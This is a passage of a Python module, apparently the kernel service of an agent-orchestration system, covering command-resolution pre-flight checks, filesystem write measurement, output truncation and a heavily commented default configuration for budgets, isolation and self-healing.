"""The kernel service: wires the organization, the work graph, memory, skills, briefs and drivers together.

Two ways for any harness to take part, neither requiring an integration:
  push  `holon dispatch`/`holon tick` claim a stage for an employee, write its brief, invoke its driver.
  pull  an employee session running anywhere calls `holon claim --as <emp>` (with its employee key),
        does the work, writes result.json, and calls `holon submit <run_id>` (with its run token).

The kernel's Python API trusts its caller's `actor`; the CLI authenticates who that is (security.py).
"""

from __future__ import annotations

import json
import os
import pwd
import re
import shlex
import shutil
import sqlite3
import subprocess
import time
import sys
import tomllib
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from pathlib import Path

from holon.capabilities import decisions, kb as kb_mod, playbooks
from holon.capabilities.context import DEFAULT_BUDGET_CHARS, compile_context, identity_card
from holon.capabilities.decisions import Decider, choice, noul, p_yes, picked
from holon.capabilities import memory as mem
from holon.capabilities.memory import Memory
from holon.capabilities import skills as skills_mod
from holon.capabilities.skills import Library
from holon.core import contract, vocab
from holon.core.contract import EnvelopeError
from holon.bylaws import units
from holon.core import db
from holon.core.db import connect, migrate, now, write_txn, close as db_close
from holon.core.ids import new_id
from holon.core.paths import Home
from holon.core.vocab import CHAIR, EXECUTIVE, STAGES, BREAKER_BOUNDARIES


# EVERY STAGE A GATE CAN BE WRITTEN AT. `automation_gates` is keyed (subject_key, stage), and the
# stage is either a real pipeline stage or one of the breaker's own boundaries -- `record_failure`
# is called with the task's own stage, and `gated_subject_keys` also offers the four boundaries.
# `_rearm_gated` used to look its row up at a hardcoded `"execute"` in three places, so a gate
# recorded on any other stage could not be found at all. Measured 2026-11-24: 50 live gates, 39 at
# a stage other than `execute` (research 12, retro 8, plan 8, approve 8, repair 2, verify 1). A
# lookup that enumerates the key spaces but not the stage space is the same defect one field over.
_GATE_STAGES = tuple(STAGES) + tuple(BREAKER_BOUNDARIES)
from holon.execution import autonomy, briefs, drivers, bylaws, grading, isolation, security, failure
from holon.execution import breaker
from holon.execution import lifecycle
from holon.execution.briefs import kernel_env
from holon.execution import policy as run_policy
from holon.execution.org import Org, approver_ref
from holon.execution.cron import Cron
from holon.execution.schedules import Schedules, unstaffed_stages, staffing_note
from holon.execution import staleness
from holon.execution.work import CHECKING, HELD, Claimant, Rules, TransitionError, Work

# `0` is OFF for a maximum only where the metric is not a RATE and zero is not a meaningful
# ceiling (the dollar bound, as in `[budget]`). The rate bounds keep their own convention: a
# rate's own maximum (1.0) is unreachable and so is off by itself, and `rejection_rate_max = 0`
# is the real bound "no rejections allowed" — not "no bound at all". See BYLAWS §6.
METRIC_ZERO_IS_OFF = ("cost_per_verified_result_max",)

# How much of a command's own output the work record keeps. A command's output IS its result, and
# the old tail-only 8000 characters threw away the beginning (what the command was doing) and left
# the rest only in a log file the collector deletes.
#
# It is DERIVED from the contract's ceiling, not chosen. It used to be a literal 262_144 while
# `contract.MAX_DOC_CHARS` is 200_000 — so a command that printed more than 200,000 characters
# produced a result the contract REJECTED: measured, the work recorded "result contract breach:
# 'documentation' exceeds 200000 characters" and the command's output was lost entirely, which is
# worse than the tail-only defect this replaced. The fences add 8 characters, so the margin keeps
# the whole envelope inside the ceiling.
SCRIPT_OUTPUT_CHARS = contract.MAX_DOC_CHARS - 64

# How many filesystem entries a script's write measurement may read. The token-less lane must stay
# cheap, so the scan is bounded and says so when it is skipped rather than reading forever.
SCRIPT_WRITE_SCAN_MAX = 5_000

# Programs that take a SCRIPT as their argument, so the script is an input the command cannot run
# without and `_command_resolves` checks it beside the interpreter. A bare name only (the resolved
# path's basename is compared), so a versioned or wrapped launcher is not silently excluded — the
# gate is deliberately narrow because its failure mode is a disabled schedule.
_INTERPRETERS = frozenset({"python", "python2", "python3", "sh", "bash", "zsh", "dash", "fish",
                           "node", "deno", "bun", "ruby", "perl", "php", "lua", "Rscript"})


def operation_commands(body) -> list[str]:
    """Every command the KERNEL will run for a body, from either shape an operation takes.

    ONE EXTRACTOR, BOTH PRE-FLIGHTS: the kernel's own pre-flight and the doctor's must read the
    same list, or an operation refused by one runs under the other -- which is how a
    `cd`-prefixed command was measured live, refused before it ran and repeating on a clock
    with the row reading healthy.

    The commands are those with an interpreter the kernel supplies. An `agent` step's command is
    a BODY's work, not the kernel's: refusing the operation for it would take the whole job down
    for text no pre-flight runs. A `sleep` step is a wait, not a program, and it is named as one
    so the doctor can find it in the schedule's text.
    """
    if not body:
        return []
    out: list[str] = []
    cmd = body.get("command")
    if isinstance(cmd, str) and cmd.strip():
        out.append(cmd.strip())
    for step in body.get("operation_steps") or []:
        if not isinstance(step, dict):
            continue
        kind = step.get("kind")
        if kind in ("agent",):
            continue        # the body runs this, not the kernel
        if kind == "sleep":
            try:
                out.append(f"sleep {int(step.get('seconds') or 0)}")
            except (TypeError, ValueError):
                continue
            continue
        text = step.get("command")
        if isinstance(text, str) and text.strip():
            out.append(text.strip())
    return out


# Shell keywords that begin a segment and name no program: `cd /tmp && ls` must be judged on
# `ls`, not on `cd`. Command position by command position, which is the rule the 2026-11-22
# resolution audit measured -- the first version looked at token zero only, so a builtin-led body
# resolved whatever came after it and a schedule that could not run stayed armed.
_SHELL_KEYWORDS = frozenset("""
    cd export set unset source . eval exec exit return shift trap wait read printf local declare
    typeset readonly pushd popd dirs alias unalias hash type command builtin ulimit umask jobs fg
    bg disown suspend logout times help history let enable getopts mapfile readarray shopt complete
    compgen caller bind break continue for while until if then elif else fi do done in case esac
    function select time coproc
""".split())

_SEGMENT_SPLIT = ("&&", "||", ";", "|", "\n")


def _command_positions(cmd: str) -> list[tuple[list[str], str]]:
    """(tokens, cwd) per command position, splitting the shell's own separators.

    `cwd` is the directory a `cd` in an earlier segment moved to, because the gate's cwd is not the
    command's: `cd <dir> && python3 tools/x.py` names a script under `<dir>`, and resolving it
    against the kernel's cwd refuses commands whose files exist.

    A segment the splitter cannot read cleanly -- a redirection, a broken quote, a `$(...)` -- is
    dropped rather than guessed at. This gate DISABLES schedules, so anything ambiguous resolves to
    "the shell decides" instead of to a refusal.

    THE SPLITTER RESPECTS QUOTES. Measured live 2026-11-24 (design-aesthetics gate
    `work:tsk_01M82ZQVFC2NC3YY5HPN8SKAXG`): a script-lane command whose printf arguments contained
    a markdown table's `|` characters was split at those pipes, and the fragments (`msg_id`,
    `title`, `---`, ...) were then reported as command positions that do not resolve. The gate
    refused a command that runs correctly -- `command_resolves` returned False for a body that
    exits 0 -- and the error message named `mkdir`, which was never the offender. A `|` inside a
    quoted string is data, not a pipe.
    """
    segments, buf, i = [], "", 0
    quote = None
    while i < len(cmd):
        ch = cmd[i]
        if quote:
            buf += ch
            if ch == "\\" and i + 1 < len(cmd):
                buf += cmd[i + 1]; i += 2
                continue
            if ch == quote:
                quote = None
            i += 1
            continue
        if ch in "\"'":
            quote = ch; buf += ch; i += 1
            continue
        hit = next((t for t in _SEGMENT_SPLIT if cmd.startswith(t, i)), None)
        if hit:
            segments.append(buf); buf = ""; i += len(hit)
            continue
        buf += ch; i += 1
    segments.append(buf)

    out, cwd = [], None
    for seg in segments:
        # THE SAFETY VALVES. A quote, a redirection or a substitution is a shape the whitespace
        # split breaks: `"/path with space/prog"` yields `"/path`, and reporting that as missing
        # would disable a schedule whose program is fine. This gate cancels work when it is wrong,
        # so an unreadable segment resolves to "the shell decides".
        if any(c in seg for c in "\"'`") or ">" in seg or "<" in seg:
            continue
        toks = seg.strip().split()
        if not toks:
            continue
        # drop `VAR=value` prefixes; the program follows them
        while toks and re.match(r"^[A-Za-z_][A-Za-z0-9_]*=", toks[0]):
            toks.pop(0)
        if not toks:
            continue
        if toks[0] in ("cd",) and len(toks) > 1:
            nxt = toks[1]
            if nxt.startswith("-"):
                continue
            base = Path(cwd) if cwd else Path.cwd()
            cwd = str((base / nxt).expanduser())
            continue
        if toks[0] in _SHELL_KEYWORDS:
            continue
        out.append((toks, str(cwd) if cwd else None))
    return out


def _resolves_in(toks: list[str], cwd: str | None) -> str | None:
    """The token in `toks` that does not resolve, or None. `cwd` is where it would run."""
    prog = toks[0]
    if prog.startswith("$") or "$(" in prog:
        return None                      # the shell decides
    if "/" in prog:
        target = Path(prog).expanduser()
        if not target.is_absolute() and cwd:
            target = Path(cwd) / target
        if not target.exists():
            return prog
    elif shutil.which(prog) is None:
        return prog
    if len(toks) > 1 and Path(prog).name in _INTERPRETERS and "/" in toks[1]:
        script = Path(toks[1]).expanduser()
        if not script.is_absolute() and cwd:
            script = Path(cwd) / script
        if not script.exists():
            return toks[1]
    return None


def command_resolves(cmd: str) -> bool:
    """Does EVERY command position in this body resolve -- its program, its interpreter's script?

    The command a schedule runs is a path the operator wrote when the operation was
    approved, and it goes stale as the world moves. Measured live 2026-11-12: the
    freelance-agency lanes named an absolute script path under the operator's
    organism tree, which no longer exists — and the schedule kept firing it, failing with `can't open file
    ... [Errno 2]` and exit 2, on a clock, forever. The lint reports the same path as an
    error (`ref.command`) and the failure was live anyway.

    So the command is checked BEFORE the work is instantiated: a command that is not
    there is not run, and the schedule is turned off with the reason written on it. A
    schedule that cannot do its work is a schedule that is over, and leaving it armed is
    how a retired system keeps announcing itself.

    THE FIRST TOKEN ALONE WAS NOT ENOUGH. `python3 /gone/script.py` resolved — the
    interpreter is installed — and then failed at fire time with exactly the error this
    gate exists to prevent, because the missing thing was an ARGUMENT. So an interpreter
    (a known one, named bare) also has its script argument checked.

    AND NEITHER WAS THE FIRST SEGMENT: `cd /tmp && /no/such/binary` resolved on the
    builtin, so a body whose program was gone still passed. The body is walked command
    position by command position, with `cd` moving what a RELATIVE path resolves against
    (`cd <dir> && python3 tools/x.py` names the script under `<dir>`).

    Deliberately narrow, because this gate DISABLES a schedule: only a `/`-bearing token
    immediately after the interpreter is treated as the script. A flag's value is never
    resolved (`--out /tmp/new.log` is a path the command may create, and disabling a
    schedule for a file it has not written yet would be a false positive that stops work).
    The residual is honest: `python3 -u /gone/x.py` is not caught, because the token after
    the interpreter is `-u`. Precision over recall, in a gate whose failure mode is
    cancelled work.

    A module-level function, not a method, because the doctor runs it over every enabled
    schedule as a pre-flight and has no Kernel method to borrow — and a check that skips the
    gate it is meant to mirror is the defect this one was added to close.
    """
    return unresolved_command_token(cmd) is None


def unresolved_command_token(cmd: str) -> str | None:
    """The token that does not resolve, or None when every command position is sound.

    `command_resolves` answers yes/no, and a schedule it disables needs more than that: "a command
    that is not there is not run, and the schedule is turned off with THE REASON written on it". A
    boolean gives no reason. This names the failing token, at whichever command position it sits, so
    the operator can fix the one path instead of guessing which of several moved.

    The walk is shared with `command_resolves` -- one implementation, one rule. A copy in the other
    would drift on the first edit, which is the failure both guards beside it name.

    Ambiguity resolves to "the shell decides", never to a refusal: this gate disables schedules, so
    a body the splitter cannot read cleanly returns None rather than reporting a token that is fine.
    """
    if not (cmd or "").strip():
        return ""            # an empty body names no program; the gate must refuse it, not wave it through
    for toks, cwd in _command_positions(cmd):
        bad = _resolves_in(toks, cwd)
        if bad:
            return bad
    return None


SCRIPT_WRITE_SCAN_DEPTH = 4
# The paths a command may name without leaving the department's reach: the system's own places.
# The PRICE reads this list (naming /etc is not reaching outside -- every command names it), and
# the WRITE SCAN reads it too (there is nothing to learn by walking /usr/bin). One list, two
# readers: a path the price forgives and the scan hunts would be two rules about one thing.
SCRIPT_IGNORED_PATHS = ("/", "/bin", "/usr", "/usr/bin", "/usr/local", "/usr/local/bin", "/etc",
                        "/dev", "/dev/null", "/proc", "/sys", "/tmp", "/var", "/var/tmp")


def _snapshot(roots: list[Path], cap: int | None = None,
              max_depth: int | None = None) -> tuple[dict[str, tuple[int, int]], bool]:
    """What exists under `roots` now: path -> (mtime in ns, size), and whether the cap was reached.

    Bounded on BOTH axes — entries and depth — because the token-less lane's whole promise is that
    it is cheap, and a measurement that costs more than the command is not worth having. A
    directory that cannot be read is skipped rather than guessed at, and the caller is told the
    scan was capped so it can say the measurement is partial instead of claiming it is complete.

    G7: partiality is a NUMBER, not a flag. 5,000 is a fixed bound on an unbounded tree, so every
    script run in a large tree reported PARTIAL -- and PARTIAL did not distinguish "6,000 files and
    I saw 5,000" from "5,000 files and I saw all of them", two facts that call for opposite
    responses. The cap stays a constant: an unbounded snapshot would make the heartbeat's own
    latency a function of the operator's disk, which the record refuses. What changes is that the
    caller is told whether the cap was reached, and prints the count beside the cap.
    """
    # Resolved inside, not in the signature: a default argument is evaluated once at definition
    # time, so `cap=SCRIPT_WRITE_SCAN_MAX` froze the constant and a test that lowered it to force a
    # partial scan had no effect at all. That is how the existing partial-scan guard caught this.
    cap = SCRIPT_WRITE_SCAN_MAX if cap is None else cap
    max_depth = SCRIPT_WRITE_SCAN_DEPTH if max_depth is None else max_depth
    out: dict[str, tuple[int, int]] = {}
    capped = False
    for root in roots:
        try:
            if root.is_file():
                st = root.stat()
                out[str(root)] = (st.st_mtime_ns, st.st_size)
                continue
            # The ROOT's own timestamp is recorded too: it is the only trace a file created and
            # REMOVED inside it leaves, and the file diff cannot see a file that is gone.
            try:
                st = root.stat()
                out[str(root)] = (st.st_mtime_ns, st.st_size)
            except OSError:
                pass
            # Symlinked DIRECTORIES are followed. Measured 2026-11-13: `os.walk` does not descend
            # into one by default, so a command that wrote through a link in its workdir wrote
            # where nothing looked -- and a link is the cheapest way to step outside the area the
            # scan covers. The cycle guard keeps a link that points at its own ancestor from
            # walking forever; the entry cap keeps the cost bounded.
            seen: set[str] = set()
            for dirpath, dirnames, filenames in os.walk(root, followlinks=True):
                try:
                    real = os.path.realpath(dirpath)
                except OSError:
                    real = dirpath
                if real in seen:
                    dirnames[:] = []
                    continue
                seen.add(real)
                depth = len(Path(dirpath).relative_to(root).parts)
                if depth >= max_depth:
                    dirnames[:] = []
                for name in dirnames + filenames:
                    if len(out) >= cap:
                        return out, True
                    try:
                        # `stat`, not `lstat`: a write THROUGH a link changes the TARGET, and the
                        # target's timestamp is what says so.
                        st = (Path(dirpath) / name).stat()
                    except OSError:
                        continue
                    out[str((Path(dirpath) / name))] = (st.st_mtime_ns, st.st_size)
        except OSError:
            continue
    return out, capped


def _writes_between(before: dict[str, tuple[int, int]], after: dict[str, tuple[int, int]],
                    roots: list[Path] | None = None) -> list[str]:
    """The paths that appeared or changed: created files, and files the command touched.

    A CREATE is the clear one. A TOUCH is reported too, because a command that rewrites a file in
    place has written it whether the content changed or not — an approver who was told a command
    only reads must not find it has been writing.
    """
    # A CONTAINER's mtime changes when a file is put inside it. The command did not write the
    # directory; it wrote the file. The roots themselves are therefore not writes.
    containers = {str(r) for r in (roots or [])}
    out = []
    for path, meta in after.items():
        if path in containers:
            continue
        if path not in before:
            out.append(path)
        elif before[path] != meta:
            out.append(path)
    # A root whose own timestamp changed and where NO direct child was reported is a write that
    # left no file: something was created and removed (or renamed) between the two snapshots, and
    # the directory is the only trace it left. Measured 2026-11-13: a command that wrote a file
    # and deleted it in the same second left NOTHING -- the file diff cannot see a file that is
    # gone, and the root was excluded from the diff as a "container". The roots are excluded above
    # because a container's timestamp changes when a file is put inside it (the file is the write,
    # not the directory) -- but when no file is reported inside, the container's change IS the
    # evidence, and it is reported as the directory that changed.
    for root in containers:
        b, a = before.get(root), after.get(root)
        if b is None or a is None or b == a:
            continue
        if not any(os.path.dirname(p) == root.rstrip("/") for p in out):
            out.append(root)
    return sorted(out)


def _keep_both_ends(text: str, limit: int) -> str:
    """The head and the tail of `text`, with the elided middle named.

    The tail carries a command's error; the head carries what it was doing. Dropping one of them
    is how a result stops being evidence.
    """
    if len(text) <= limit:
        return text
    half = limit // 2
    dropped = len(text) - limit
    return f"{text[:half]}\n... [{dropped} characters elided] ...\n{text[-half:]}"

DEFAULT_CONFIG = {
    "context": {"budget_chars": DEFAULT_BUDGET_CHARS, "recall_floor_chars": 3600, "unread_cap": 3},
    "planner": {"enforce_read_only": True, "trust_harness_read_only": False, "guard_ignore": []},
    "grading": {},
    "autonomy": {},
    "pipeline": {},
    # M-5/M-7 knobs. `0` is OFF for the window, the file's one convention for an unset ceiling:
    # the machinery ships, the number is the Chair's (docs/BYLAWS.md §6). `steering_slots` is the
    # reachability budget and `novelty_slots` the exploration term inside it.
    "memory": {"promotion_threshold": mem.DEFAULT_PROMOTION_THRESHOLD,
                  "review_days": mem.DEFAULT_REVIEW_DAYS,
                  "steering_slots": mem.DEFAULT_STEERING_SLOTS,
                  "novelty_slots": mem.DEFAULT_NOVELTY_SLOTS,
                  "steering_chars": mem.DEFAULT_STEERING_CHARS,
                  # F4: a window for the items themselves, not only for the logs. 0 = keep, the same
                  # convention every other retention window uses.
                  "expire_days": 0,
                  # G5: whether stage/path/playbook-scoped rules reach a brief. Off by default.
                  "rules_enabled": False},
    # The dream pass (0009). `enabled` is the only key that decides whether the loop runs it at all;
    # `auto_commit` is separate and defaults to False, because a pass that wrote to memory without a
    # reader is exactly the unattended write this whole subsystem exists to avoid.
    "dream": {"enabled": False, "auto_commit": False, "limit": 200, "lease_s": 900},
    "healing": {"incident_dept": "", "lease_expiries_for_incident": 2, "schedule_failures_for_incident": 3,
                "run_failures_for_incident": 3, "doctor_every_min": 30, "backup_every_h": 24, "backup_to": "",
                # THE HEAL LAYER (2026-12-01). Detection was never the gap: 24 doctor errors and
                # 10 failed units sat on a live instance that reported all of them and repaired
                # none. `autoheal` lets the sweep rewrite what the KERNEL owns when the fix is a
                # fact rather than a judgement (a recorded root that is stale by definition of
                # what is running), and opens `repair` work for the classes only a body can fix,
                # routed to a department that can actually perform one. It never edits a unit,
                # restarts a service or widens an authority: those need their owner.
                "autoheal": True,
                # Widen the host sweep from the units that name THIS instance to every user unit.
                # Off by default: a kernel that adopted no foreign unit must not page the Chair
                # about somebody else's broken backup job (`holon automation adopt` is the opt-in
                # that makes a unit this estate's business).
                "host_units": False,
                # N-4: OFF by default, and the default holds. Machine checks in an agent-authored
                # workdir run as the Chair user when the isolation boundary is absent; this switch is
                # the operator's deliberate "I know, run them anyway" for a scratch instance or a test.
                "allow_unisolated_exec": False,
                # O-1: OFF by default, and the default holds. A recurring orphan-key sweep runs on
                # this interval; a fresh install that never sets it accumulates nothing to sweep.
                "keys_gc_every_h": 0,
                "build_regression_samples": 10, "build_regression_drop": 0.25,
                # R2: the class-aware circuit breaker is OFF by default, and the default holds. The
                # heartbeat imports the working tree, so a gate nobody tested must not start
                # refusing claims on the next tick -- and `holon config set healing breaker_enabled
                # true` is a Chair act, not an upgrade side effect.
                "breaker_enabled": False,
                # Item #4 of the tandem record: how many times ONE cause may open an incident before
                # the recurrence itself becomes work. 0 = off. Three, because two occurrences can be
                # one job happening twice; three is a fact about the system rather than about a task.
                "incident_repeat_threshold": 3,
                # Item #5's second gate: how many INDEPENDENT successes (distinct experiment works
                # with a complete, improving assay) a variation needs before it may be promoted past
                # the skill rung. Three, for the same reason the recurrence threshold is three: two
                # can be one job happening twice.
                "promotion_successes": 3,
                # G2: the rubric is a sensor, not a gate someone remembers to run. Same cadence as
                # doctor, and 0 turns it off. Measured cost of leaving it manual, this session: a
                # schema/vocabulary split, a ledger row naming a test that did not exist, and a
                # config key with no BYLAWS row all sat in the tree while the heartbeat ran clean.
                "lint_every_min": 30, "dossier_per_tick": 2},
    # M-4: memory's own logs. 0 = keep, like every other window here; the Chair names one.
    "retention": {"runs_days": 0, "messages_days": 0, "episodes_days": 0, "recall_log_days": 0,
                  "context_log_days": 0, "usage_log_days": 0,
                  "backup_max_age_days": 7, "backup_keep": 3},
    "pilot": {"depts": []},   # pilot departments: outside-reach floors at G4 — the Chair's call, job by job
    # G4 (the Chair-key-free external intake): [intake.dept.<slug>] names the grade floor and
    # the task classes a department's intake key may file. The key itself lives with the
    # scanner; only its hash is stored, and the key can never approve or decide.
    "intake": {"dept": {}},
    # [dept.<slug>] -- what a department LARUNS, declared where the kernel can see it.
    #
    # A department's scripts were reachable only by knowing the path:
    # `python3 departments/<slug>/scripts/<file>.py`. Measured 2026-11-16: 136 argparse
    # CLIs across 14 locations, and nothing in the tree declared which of them a
    # department owns or what one is for -- so `holon` could not list them, an agent
    # had to guess a filename, and a script could be deleted (or added) with no record
    # that the department's surface had changed.
    #
    # `entrypoints` names them; `undeclared` is the explicit, reasoned exception list,
    # so a new script is a lint failure until someone either declares it or writes down
    # why it is internal. Neither key is a grant: reach still comes from [scope].
    "dept": {},
    # department secrets (G8, docs/BYLAWS.md §6): [secrets.dept.<slug>] VAR = path to a 0600 key file;
    # resolved into the run's environment at claim — the value never lives in config
    "secrets": {"dept": {}},
    # `0` is OFF for a maximum only where the metric is not a rate and zero is not a meaningful
    # ceiling. The rate bounds keep their own convention: a rate's own maximum (1.0) is
    # unreachable and so is off by itself, and `rejection_rate_max = 0` is the real bound "no
    # rejections allowed". See BYLAWS §6.
    "cadence": {"dept_retro_days": 7, "dept_retro_min_proposals": 1, "probation_days": 14,
                # A metric BREACH opens a department retro on its own, much shorter cadence than
                # the weekly one — a department out of bounds is reviewed within the day, not in
                # seven. It is rate-limited separately because a breach that persists would
                # otherwise open a retro on every tick, and each retro is work with a body behind
                # it: the loop would spend the very tokens the discipline exists to save.
                "dept_retro_breach_days": 1,
                # How often the Branch E intake reads its sources. Every source except the
                # recurring-incident count costs a `metrics()` pass per department, and
                # `_department_retros` already pays that on every tick: a second full pass doubled
                # the heartbeat's most expensive loop. Measured before this key existed, the intake
                # ran every two minutes; sixty is the same cadence shape as `doctor_every_min`, and
                # 0 turns it off. The ledger it writes is still readable at any time
                # (`holon variation list`), so the cadence costs freshness and nothing else.
                # 0 = off, and the ONE default here that is not on. Everything else in this block
                # is a reading or an incident, which costs nothing to leave running. This loop OPENS
                # WORK: it buys bodies. Branch E is complete and tested either way -- the ledger
                # records shortfalls, the Assay measures what closed, the three gates refuse what
                # cannot be shown -- and arming it is a one-line change once an operator has read a
                # few assays and decided the spend is worth it. Shipping an unrequested hourly spend
                # is the kind of surprise the autonomous-operation ruling is not asking for.
                "evolution_intake_every_min": 0,
                # How long after a failed experiment the intake may open another against the same
                # stated shortfall. 0 = off, and the machinery ships with it off: one experiment per
                # shortfall by default, because a retry opens a body and the operator has not said
                # this shortfall is worth three. Setting it is what makes the promotion gate's N
                # reachable at all -- until then it refuses, honestly, for want of successes.
                "evolution_retry_days": 0},
    # a department rate past its bound (over min_samples) makes its retro due without proposals;
    # a _min of 0 or a _max of 1 turns that bound off
    "metrics": {"min_samples": 5, "verify_pass_rate_min": 0.5, "rework_rate_max": 0.5, "rejection_rate_max": 0.5,
                "rubric_agreement_min": 0.8,
                # The token economy, bounded. `agent_share_max` is the share of a department's work
                # in a body-waking lane. It is OFF by default (`_max = 1`), because the kernel does
                # not know what a department is FOR: a department whose work is judgement work
                # legitimately runs near 1.0, so the kernel has no opinion — this is an operator's
                # dial. `cost_per_verified_result_max` is the same fact in money, and is also off by
                # default (0 = no cap, as in [budget]): the kernel does not know the price of a body
                # run on THIS instance's model, so it cannot pick a ceiling for the operator.
                # `repeat_count_max` is how many times the department did its single most frequent
                # body-waking kind of job — that repetition is the signal that the job is a command,
                # not a judgement. Each names the metric that would show the quality cost, and the
                # breach message prints it, so the reader sees the number and the cost together.
                "agent_share_max": 1.0, "cost_per_verified_result_max": 0, "repeat_count_max": 30},
    # TWO ceilings, because "how much work may this department do in a day" and "how many times
    # may it try" are different questions and the answer to one is not the answer to the other.
    #   max_runs_per_dept_per_day     -- every run STARTED in the last 24h counts. This is the
    #                                    runaway bound: a department in a failure loop cannot
    #                                    spin forever.
    #   max_results_per_dept_per_day  -- only runs that PRODUCED A RESULT count. This is the
    #                                    budget of work, and it is what the wakes were eating:
    #                                    measured live 2026-11-12, `oss-growth` had 5 runs and
    #                                    0 results in 24h (4 crashed, 1 timed out) while its
    #                                    seven scheduled operations could not start, because
    #                                    the failures had spent the allowance the operations
    #                                    needed. A body that ran and REPORTED a failure did its
    #                                    job; a body that died produced nothing and must not be
    #                                    charged for work nobody received.
    # 0 = no cap. Absent `max_results...` falls back to `max_runs...`, which is the old
    # behaviour exactly.
    "budget": {"max_running_per_dept": 0, "max_runs_per_dept_per_day": 0,   # 0 = no cap
               "max_results_per_dept_per_day": 0,
               "results_cap_blocks": True,   # False: the results ceiling REPORTS, it does not stop work
               "tokens_per_run": 0, "cost_per_run": 0.0,   # H5: compiled into policy.json; 0 = no cap
               "max_tokens_per_dept_per_day": 0, "max_usd_per_dept_per_day": 0.0,
               "reservation_tokens_per_run": 0, "reservation_usd_per_run": 0.0,
               # R3: lift every RUN and SPAWN ceiling while leaving the breaker live. Default false,
               # and the default holds -- the heartbeat imports the working tree, so a flag nobody
               # tested must not start lifting ceilings on the next tick.
               "unlimited": False,
               "max_script_spawns_per_tick": 8},   # 8 by default; 0 = unbounded
    "notify": {"command": "", "dropped_marker": ""},   # e.g. a chat CLI with {message}; empty = no
                                                        # notifications. dropped_marker: the text the
                                                        # command prints when it had nowhere to deliver,
                                                        # so an exit 0 that delivered nothing is not read
                                                        # as a success (see Kernel.notify)
    "events": {"cooldown_s": 300},   # an event operation fires at most once per this (H7)
    "chair": {"channels": []},       # '<platform>:<user id>' refs whose channel messages are the Chair's (H8)
    # The conversational surface (2026-11-24 plan, C-2). `agents` is the load-bearing key: it is
    # an ALLOWLIST, so an employee added tomorrow is not reachable from the phone until someone
    # adds them here -- the same shape as `[chair] channels` deciding who may run Chair commands.
    # `enabled` is separate from the allowlist because a surface with an empty allowlist and
    # `enabled: true` is a service that starts, passes its health check, and refuses everyone;
    # one flag is what an operator flips to stop it.
    "conversational": {"enabled": False, "agents": [], "socket": "", "max_sessions": 8},
    # what employees may reach beyond their work's workdir; [scope.dept.<slug>] adds to it per department
    "scope": {"roots": [], "commands": [], "act_commands": []},
    # the operator's FIRST-PARTY capability roots (docs/BYLAWS.md §14): the trees that hold the
    # utilities this organization owns. lint scans them for an executable that no unit declares —
    # an installed capability nobody declared is invisible to every body, which is how an agent
    # comes to reinvent a tool that already exists. Empty = the check is off (the default, because
    # a kernel cannot know which trees are first-party on a machine it has never seen)
    "capability": {"roots": []},
    # machine checks the kernel runs in the workdir after every execute, before any verifier;
    # [checks.dept.<slug>] and [checks.class.<task_class>] add their own
    "checks": {
        "commands": [],
        "timeout_s": 600,
        "cache_reusable": False,
        "sandbox": "none",
        "sandbox_image": "python:3.12-slim",
    },
    # lanes (docs/BYLAWS.md §10): fast = one session for operation (G0) work; script = the kernel runs a command
    "lanes": {"fast": True, "script_timeout_s": 600, "external_p_max": 0.5,
              "max_body_firings_per_day": 4},
    # a decision model for lane choice, rubric judging, failure triage and routing; empty url = off
    "classifier": dict(decisions.DEFAULTS),
    # the trust boundary (docs/BYLAWS.md §11): agents run as agent_user, through the runner, and reach the
    # organization only through the broker; empty agent_user = off (agents run as the kernel's user)
    "isolation": {"agent_user": "", "broker": "", "runner": "", "grants": [], "reads": [],
                  "worktrees": False, "path_claims": False},
    # playbooks (docs/BYLAWS.md §12): refinement is due after refine_after runs on a version, on any verifier
    # failure or judge/verifier disagreement, or when a criterion averages below the pass bar over
    # min_judged results; a task class gets its first playbook after class_after verified results
    "playbooks": {"refine_after": 5, "min_judged": 2, "class_after": 3},
    # objectives: reviewed when their pool finishes a cycle, and at least every review_every_days
    "objectives": {"review_every_days": 7},
    # smoke checks (docs/BYLAWS.md §13): [[smoke.checks]] for everyone, [[smoke.dept.<slug>.checks]] or
    # [smoke.dept.<slug>] file = "<toml with [[checks]]>" per department; a critical failure blocks the
    # department's agents until it passes; results are cached for every_min
    "smoke": {"checks": [], "every_min": 30, "timeout_s": 60},
}
OBJECTIVE_PLAN = (
    "This work is an objective: an outcome the organization pursues over time, judged by the key results in its "
    "acceptance. Decompose it (kind `decompose`) into the pool that achieves it: one-off work for what is done "
    "once, and operations for what must happen repeatedly. A child with a `cron` is an operation: give it a `lane` "
    "(`script` with a `command` when the job is deterministic; `fast` for small, bounded judgment; `full` for "
    "open-ended work that needs its own plan each time) and a `rubric`: checkable criteria that tie each result "
    "to the key results. Operations and their rubrics start rough on purpose: every verified run refines their "
    "playbook, and the objective's review reshapes the pool.")
OBJECTIVE_REVIEW = (
    "Review this objective against its key results, using the dashboard below. Say in `summary` how far each key "
    "result is, and in `cause` what most limits progress. Your `actions` reshape the pool: new one-off work, new "
    "operations (`cron`, `lane`, `rubric`; an operation waits for its approver), or work to change an operation or its "
    "playbook. Retiring an operation is the Chair's (`holon schedule disable`): ask for it in an action. Set "
    "`objective_met` only when every key result is met by verified results.")
def _since_days(days: float) -> str:
    """An ISO timestamp `days` ago -- the window start for a cadence expressed in days.

    Named because three places compare a stored timestamp against "N days ago" (`_experiment_due`,
    `_objective_reviews`' window, and the assay's own), and a comparison written inline three times
    is three chances for one of them to compare against the wrong side of now.
    """
    return (datetime.now(timezone.utc) - timedelta(days=days)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def _metric_brief(m: dict) -> str:
    """The metrics as a body reads them: the number, its sample size, and no number at all when
    there is none.

    `value: None` read as "nothing happened" is a different fact from "no sample yet", and a
    sensor with no `n` is a number nobody can bound -- so the brief says which is which.
    """
    lines = []
    for k, v in m.items():
        if not isinstance(v, dict) or "value" not in v:
            continue
        val = v.get("value")
        shown = "no sample yet" if val is None else (f"{val:.4g}" if isinstance(val, float) else str(val))
        n = v.get("n")
        lines.append(f"- {k}: {shown}" + (f" (n={n})" if n is not None else ""))
    return "\n".join(lines) or "- no metrics recorded for this window"


# what each lane costs and is for: the classifier's options, and the order "cheapest first" means
LANE_OPTIONS = {
    "script": "deterministic: fixed inputs and fixed steps with no judgment; a shell or Python command does it "
              "the same way every time",
    "fast": "needs some language judgment (read, summarise, classify, draft, decide) but is small, bounded and "
            "operation; one agent session does it",
    "full": "open-ended, multi-step, risky, novel or consequential; needs a plan, an approval and an independent "
            "check",
}
assert tuple(LANE_OPTIONS) == vocab.LANES
# How often a running SCRIPT command is asked whether its run is still the organization's. The body
